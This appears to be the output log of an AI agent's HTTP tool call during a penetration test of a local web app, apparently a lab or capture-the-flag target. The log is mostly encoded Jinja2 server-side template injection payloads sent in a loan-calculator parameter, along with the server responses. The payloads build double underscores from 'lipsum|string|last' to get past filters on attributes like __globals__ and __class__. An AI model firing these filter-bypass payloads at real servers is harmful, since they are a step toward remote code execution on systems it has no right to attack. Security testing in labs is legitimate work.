<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>


--- Request #6 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527doc%2527~u~u%29%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527doc%2527~u~u%29%29%25%7D&term=60
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 10ms
request #6 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527doc%2527~u~u%29%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-307029936.txt
Response:
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 04:51:28 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>


=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527glo%2527~u~u~%2527bals%2527~u~u%29%29%25%7D&term=60 | 500 | 265 | 9ms | 
2 | /total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cstring%7Clast%7Cint%29%25%7D&term=60 | 200 | 130 | 14ms | 
3 | /total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527class%2527~u~u%29%29%25%7D&term=60 | 500 | 265 | 8ms | 
4 | /total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28cycler%7Cattr%28u~u~%2527init%2527~u~u%29%29%25%7D&term=60 | 500 | 265 | 11ms | 
5 | /total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28u~u~%2527name%2527~u~u%7Cint%29%25%7D&term=60 | 500 | 265 | 12ms | 
6 | /total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527doc%2527~u~u%29%29%25%7D&term=60 | 500 | 265 | 10ms | 

[info] multi-packet summary: requests=6, sent=6, responses=6, filtered=0, errors=0, status=map[200:1 500:5]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/27_do_http_request_ssti_variants_debug/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/27_do_http_request_ssti_variants_debug/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/27_do_http_request_ssti_variants_debug/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/27_do_http_request_ssti_variants_debug/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/27_do_http_request_ssti_variants_debug/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/27_do_http_request_ssti_variants_debug/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/27_do_http_request_ssti_variants_debug/manifest.json)
